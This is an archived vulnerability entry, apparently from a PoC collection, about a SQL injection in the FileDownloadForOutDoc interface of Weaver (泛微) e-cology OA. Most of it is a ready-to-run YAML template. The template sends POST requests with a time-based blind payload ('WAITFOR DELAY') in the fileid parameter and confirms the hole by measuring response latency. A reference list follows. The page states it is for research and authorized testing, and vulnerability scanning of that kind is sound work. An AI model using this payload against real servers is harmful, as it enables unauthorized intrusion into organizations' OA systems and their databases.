---
title: 'ecology-filedownloadforoutdoc-sqli: 泛微 OA filedownloadforoutdoc - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-filedownloadforoutdoc-sqli.yaml
biupoc_url: https://poc.biu.life/ti/OWEYr33yeCAQLiy7zjegbi46Xqblzxj7WtF5bxop3U2XMnJT3eFeMLPsIyQOKe4_IojIdbdFyex0AnCTq59o4ZIq6W_-msdREgWePFo-nHWaigq-NRdK5T0
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-e-cology-FileDownloadForOutDoc%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/643485663
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://cn-sec.com/archives/1889671.html
- https://www.secrss.com/articles/56489
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdqa0
- https://github.com/izzz0/E-Cology9.0-SQL-POC
- https://cn-sec.com/archives/1871850.html
- https://stack.chaitin.com/vuldb/detail/53b83df2-32c0-4152-a7d9-3da5b80118d7
- https://github.com/FeiNiao/ecology_oa_FileDownloadForOutDoc_sql
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/ecology-oa/ecology-oa-filedownloadforoutdoc-sqli.yaml
---

# ecology-filedownloadforoutdoc-sqli: 泛微 OA filedownloadforoutdoc - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OWEYr33yeCAQLiy7zjegbi46Xqblzxj7WtF5bxop3U2XMnJT3eFeMLPsIyQOKe4_IojIdbdFyex0AnCTq59o4ZIq6W_-msdREgWePFo-nHWaigq-NRdK5T0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微 OA filedownloadforoutdoc interface has SQL injection

## PoC

```yaml
id: ecology-filedownloadforoutdoc-sqli

info:
  name: 泛微 OA filedownloadforoutdoc - SQL injection
  author: zan8in
  severity: critical
  verified: true
  description: 泛微 OA filedownloadforoutdoc interface has SQL injection
  tags: ecology,sqli
  created: 2023/07/11

set:
  rand0: randomInt(100,199)
  rand1: randomInt(200,299)
  rand2: randomInt(300,399)
  rand3: randomInt(400,499)
rules:
  # r0:
  #   request:
  #     type: go
  #     data: ecology-filedownloadforoutdoc-sqli
  #   expression: |
  #     !response.raw.bcontains(b'No ecologyFiledownloadforoutdocSqli')
  r0:
    request:
      method: POST
      path: /weaver/weaver.file.FileDownloadForOutDoc
      body: isFromOutImg=1&fileid={{rand0}}+WAITFOR+DELAY+'0:0:10'
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: POST
      path: /weaver/weaver.file.FileDownloadForOutDoc
      body: isFromOutImg=1&fileid={{rand0}}+WAITFOR+DELAY+'0:0:6'
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: POST
      path: /weaver/weaver.file.FileDownloadForOutDoc
      body: isFromOutImg=1&fileid={{rand0}}+WAITFOR+DELAY+'0:0:10'
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: POST
      path: /weaver/weaver.file.FileDownloadForOutDoc
      body: isFromOutImg=1&fileid={{rand0}}+WAITFOR+DELAY+'0:0:6'
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_ecology-filedownloadforoutdoc-sqli-泛微-oa-filedownloadforoutdoc-sql-injection.yaml`](../../pocs/2025/2025_ecology-filedownloadforoutdoc-sqli-泛微-oa-filedownloadforoutdoc-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-filedownloadforoutdoc-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-e-cology-FileDownloadForOutDoc%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/643485663
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://cn-sec.com/archives/1889671.html
- https://www.secrss.com/articles/56489
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdqa0
- https://github.com/izzz0/E-Cology9.0-SQL-POC
- https://cn-sec.com/archives/1871850.html
- https://stack.chaitin.com/vuldb/detail/53b83df2-32c0-4152-a7d9-3da5b80118d7
- https://github.com/FeiNiao/ecology_oa_FileDownloadForOutDoc_sql
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/ecology-oa/ecology-oa-filedownloadforoutdoc-sqli.yaml
